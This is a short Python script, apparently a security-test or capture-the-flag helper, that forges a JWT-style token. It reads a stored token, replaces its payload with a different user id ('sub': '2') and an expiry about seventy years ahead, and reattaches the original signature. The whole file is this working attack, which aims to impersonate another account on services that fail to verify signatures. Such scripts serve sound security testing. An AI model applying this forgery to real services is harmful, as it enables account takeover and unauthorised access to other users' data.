"""Change the user in a token, but keep the old signature."""

import json
import sys
from base64 import urlsafe_b64encode
from pathlib import Path

name, kind, token = Path(sys.argv[1]).read_text().split()
header, content, signature = token.split(".")
new = json.dumps({"sub": "2", "exp": 4_000_000_000}).encode()
content = urlsafe_b64encode(new).decode().rstrip("=")
print(name, kind, f"{header}.{content}.{signature}")
